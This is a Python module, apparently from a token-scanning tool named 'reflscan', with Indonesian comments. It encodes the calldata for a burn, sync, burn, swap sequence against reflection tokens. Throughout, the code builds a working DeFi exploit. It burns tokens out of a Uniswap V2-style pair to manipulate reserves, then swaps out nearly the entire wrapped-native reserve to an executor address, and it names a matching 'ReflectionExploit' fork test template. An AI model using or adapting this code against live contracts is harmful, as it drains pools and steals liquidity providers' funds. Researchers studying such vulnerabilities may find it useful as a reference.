"""Encoder calldata untuk urutan burn -> sync -> burn -> swap.

Encoding memakai `eth_abi.encode` (API terverifikasi, docs eth-abi) dan selector
dihitung dari `keccak(text=...)` via `eth_utils` — bukan konstanta yang ditulis
tangan, sehingga tidak ada peluang salah ketik signature.

Semua fungsi di sini murni membangun `bytes`; tidak ada koneksi jaringan.
"""

from eth_abi import encode
from eth_utils import keccak

from reflscan.models import PlanCall

BURN_FROM_SIG = "burn(address,uint256)"
BURN_SIG = "burn(uint256)"
SYNC_SIG = "sync()"
SWAP_SIG = "swap(uint256,uint256,address,bytes)"
BALANCE_OF_SIG = "balanceOf(address)"
GET_RESERVES_SIG = "getReserves()"
TOKEN0_SIG = "token0()"


def selector(signature: str) -> str:
    """4-byte selector sebagai `0x…` dari teks signature."""
    return "0x" + keccak(text=signature)[:4].hex()


def encode_burn(variant: int, amount: int, from_address: str | None = None) -> str:
    """Calldata `burn` sesuai varian.

    Varian 0: `burn(address,uint256)` — `from_address` wajib (alamat yang dibakar,
    yaitu pair). Varian 1: `burn(uint256)` — targetnya `msg.sender`, jadi parameter
    alamat tidak ada.
    """
    if variant == 0:
        if from_address is None:
            raise ValueError("varian 0 butuh from_address (alamat yang dibakar)")
        payload = encode(["address", "uint256"], [from_address, amount])
        return selector(BURN_FROM_SIG) + payload.hex()
    if variant == 1:
        return selector(BURN_SIG) + encode(["uint256"], [amount]).hex()
    raise ValueError(f"burn_variant harus 0 atau 1, bukan {variant!r}")


def encode_sync() -> str:
    """Calldata `sync()` pair (tanpa argumen)."""
    return selector(SYNC_SIG)


def encode_swap(token_is_token0: bool, wbnb_out_wei: int, recipient: str) -> str:
    """Calldata `swap(uint256,uint256,address,bytes)` langsung ke pair.

    `amountOut = reserve - 1` (bukan reserve penuh — V2 menuntut out < balance),
    sisi token keluar 0, dan `data` kosong karena tidak ada callback.
    """
    amount0_out = 0 if token_is_token0 else wbnb_out_wei
    amount1_out = wbnb_out_wei if token_is_token0 else 0
    payload = encode(
        ["uint256", "uint256", "address", "bytes"],
        [amount0_out, amount1_out, recipient, b""],
    )
    return selector(SWAP_SIG) + payload.hex()


def build_calls(
    *,
    token: str,
    pair: str,
    burn_variant: int,
    burn1_amount: int,
    burn2_amount: int,
    wbnb_out_wei: int,
    executor: str,
    token_is_token0: bool,
) -> list[PlanCall]:
    """Empat panggilan berurutan, sama seperti template fork `ReflectionExploit.t.sol.j2`."""
    burn1_target = pair if burn_variant == 0 else None
    return [
        PlanCall(
            order=1,
            description=(
                f"burn #1: {burn1_amount} wei"
                + (" dari pair (collapse balance)" if burn_variant == 0 else " (saldo executor)")
            ),
            to=token,
            data=encode_burn(burn_variant, burn1_amount, burn1_target),
        ),
        PlanCall(
            order=2,
            description="sync(): reserve pair ditimpa balanceOf(pair) saat ini",
            to=pair,
            data=encode_sync(),
        ),
        PlanCall(
            order=3,
            description=(
                f"burn #2: {burn2_amount} wei"
                + (" dari pair (inflasi)" if burn_variant == 0 else " (saldo executor)")
            ),
            to=token,
            data=encode_burn(burn_variant, burn2_amount, burn1_target),
        ),
        PlanCall(
            order=4,
            description=(
                f"swap: keluarkan {wbnb_out_wei} wei wrapped native ke {executor} "
                "(amountOut = reserve - 1, bukan reserve penuh)"
            ),
            to=pair,
            data=encode_swap(token_is_token0, wbnb_out_wei, executor),
        ),
    ]